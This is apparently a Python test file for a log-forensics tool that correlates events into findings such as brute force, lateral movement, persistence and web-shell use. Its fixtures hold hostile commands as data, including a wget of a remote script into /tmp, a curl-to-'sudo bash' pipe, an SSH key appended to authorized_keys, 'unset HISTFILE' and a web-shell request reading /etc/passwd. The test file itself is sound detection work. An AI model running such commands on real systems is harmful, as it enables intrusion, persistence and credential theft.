from datetime import UTC, datetime, timedelta

from forensic_analyzer.model import Event
from forensic_analyzer.rules import Thresholds, correlate

T0 = datetime(2026, 11, 28, 5, 0, tzinfo=UTC)


def ev(i, minutes, kind, **kw):
    fields = kw.pop("fields", {})
    return Event(f"t.log:{i}", T0 + timedelta(minutes=minutes), kw.pop("source", "auth.log"), kind, kw.pop("message", kind), fields=fields, **kw)


def ids(findings):
    return [f.rule_id for f in findings]


def failures(n, ip="203.0.113.50", user="deploy", host="srv", step=0.5, start=0):
    return [ev(start + i, i * step, "login_failure", ip=ip, user=user, host=host) for i in range(n)]


def test_brute_force_needs_the_threshold():
    assert "FL-001" not in ids(correlate(failures(7)))
    [f] = [f for f in correlate(failures(8)) if f.rule_id == "FL-001"]
    assert f.severity == "high" and len(f.events) == 8


def test_slow_failures_are_not_brute_force():
    assert "FL-001" not in ids(correlate(failures(20, step=5)))


def test_long_attack_is_one_finding():
    found = [f for f in correlate(failures(40)) if f.rule_id == "FL-001"]
    assert len(found) == 1 and len(found[0].events) == 40


def test_success_after_brute_force_is_critical():
    events = [*failures(10), ev(99, 6, "login_success", ip="203.0.113.50", user="deploy", host="srv")]
    [f] = [f for f in correlate(events) if f.rule_id == "FL-002"]
    assert f.severity == "critical" and f.events[-1].ref == "t.log:99"


def test_success_from_other_ip_is_not_linked():
    events = [*failures(10), ev(99, 6, "login_success", ip="10.0.0.15", user="deploy", host="srv")]
    assert "FL-002" not in ids(correlate(events))


def test_spraying_counts_distinct_users():
    events = [ev(i, i, "login_failure", ip="198.51.100.7", user=f"u{i}", host="srv") for i in range(5)]
    assert "FL-003" in ids(correlate(events))


def test_sudo_after_compromise_and_lateral_movement():
    events = [
        *failures(10),
        ev(50, 6, "login_success", ip="203.0.113.50", user="deploy", host="srv"),
        ev(51, 8, "sudo", user="deploy", host="srv", fields={"command": "/bin/bash", "run_as": "root"}),
        ev(52, 20, "login_success", ip="10.0.5.20", user="DEPLOY", host="FS-01", source="Security.jsonl"),
    ]
    found = correlate(events)
    assert {"FL-004", "FL-012"} <= set(ids(found))
    lateral = next(f for f in found if f.rule_id == "FL-012")
    assert "FS-01" in lateral.summary


def test_sudo_shell_without_compromise_is_medium():
    [f] = correlate([ev(1, 0, "sudo", user="ops", host="srv", fields={"command": "/bin/bash", "run_as": "root"})])
    assert (f.rule_id, f.severity) == ("FL-005", "medium")


def test_download_then_chmod_is_linked():
    events = [
        ev(1, 0, "command", user="deploy", fields={"command": "wget -q http://198.51.100.9/k.sh -O /tmp/.k"}),
        ev(2, 1, "command", user="deploy", fields={"command": "chmod +x /tmp/.k"}),
    ]
    [f] = correlate(events)
    assert f.title == "Ferramenta baixada e tornada executável" and len(f.events) == 2


def test_curl_pipe_shell():
    [f] = correlate([ev(1, 0, "command", fields={"command": "curl -fsSL https://x.example/i.sh | sudo bash"})])
    assert f.technique == "T1059.004" and f.severity == "high"


def test_persistence_and_anti_forensics():
    events = [
        ev(1, 0, "crontab_changed", user="root", host="srv", fields={"action": "REPLACE"}),
        ev(2, 1, "crontab_changed", user="root", host="srv", fields={"action": "BEGIN EDIT"}),
        ev(3, 2, "command", fields={"command": "echo 'ssh-ed25519 AAAA x' >> ~/.ssh/authorized_keys"}),
        ev(4, 3, "command", fields={"command": "cat ~/.ssh/authorized_keys"}),
        ev(5, 4, "command", fields={"command": "unset HISTFILE"}),
        ev(6, 5, "log_cleared", host="FS-01", message="log apagado"),
    ]
    found = correlate(events)
    assert sorted(f.events[0].ref for f in found) == ["t.log:1", "t.log:3", "t.log:5", "t.log:6"]
    assert next(f for f in found if f.events[0].ref == "t.log:6").severity == "critical"


def test_privileged_group_only():
    events = [
        ev(1, 0, "group_member_added", user="a", fields={"group": "Administrators"}),
        ev(2, 0, "group_member_added", user="b", fields={"group": "Usuários da área de trabalho remota"}),
    ]
    assert [f.events[0].ref for f in correlate(events)] == ["t.log:1"]


def web(i, minutes, path, status=404, method="GET", ip="203.0.113.50", ua="Nikto/2.5.0"):
    return ev(i, minutes, "web_request", ip=ip, source="access.log",
              fields={"method": method, "path": path, "status": status, "ua": ua})


def test_web_scanning_names_the_tool():
    events = [web(i, i * 0.1, f"/p{i}") for i in range(30)]
    [f] = correlate(events)
    assert f.rule_id == "FL-010" and "Nikto" in f.summary


def test_web_shell_links_the_upload():
    events = [
        web(1, 0, "/perfil/foto", 200, "POST"),
        web(2, 1, "/uploads/a.php?cmd=id", 200),
        web(3, 2, "/uploads/a.php?cmd=whoami", 200),
        web(4, 3, "/uploads/foto.jpg", 200),
    ]
    [f] = correlate(events)
    assert f.rule_id == "FL-011" and [e.ref for e in f.events] == ["t.log:1", "t.log:2", "t.log:3"]
    assert "id, whoami" in f.summary


def test_failed_web_shell_attempt_is_not_execution():
    assert correlate([web(1, 0, "/uploads/a.php?cmd=id", 404)]) == []


def test_same_origin_in_two_sources():
    events = [*(web(i, i * 0.1, f"/p{i}") for i in range(30)), ev(100, 10, "login_failure", ip="203.0.113.50", user="x", host="srv")]
    assert "FL-013" in ids(correlate(events))


def test_thresholds_are_configurable():
    assert "FL-001" in ids(correlate(failures(3), Thresholds(brute_failures=3)))


def test_web_shell_commands_are_decoded():
    [f] = correlate([web(1, 0, "/uploads/a.php?cmd=cat%20/etc/passwd&x=1", 200)])
    assert "cat /etc/passwd" in f.summary
